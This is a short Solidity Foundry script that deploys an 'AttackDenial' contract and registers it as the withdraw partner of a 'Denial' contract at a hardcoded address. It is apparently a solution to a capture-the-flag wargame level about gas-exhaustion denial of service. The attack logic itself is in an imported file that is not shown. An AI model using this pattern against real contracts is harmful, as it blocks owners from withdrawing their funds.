//SPDX-License-Identifier: MIT

pragma solidity ^0.8.0;

import {Script} from "forge-std/Script.sol";
import {Denial} from "../src/Denial.sol";
import {AttackDenial} from "../src/AttackDenial.sol";

contract AttackDenialScript is Script {
    address payable target = payable(0x4DeF2A92a90342Ce45EB621c0bAB4200FAD53E4c);
    AttackDenial _attack;

    function run() public {
        vm.startBroadcast();
        _attack = new AttackDenial();

        Denial denial = Denial(target);

        denial.setWithdrawPartner(address(_attack));
        vm.stopBroadcast();
    }
}
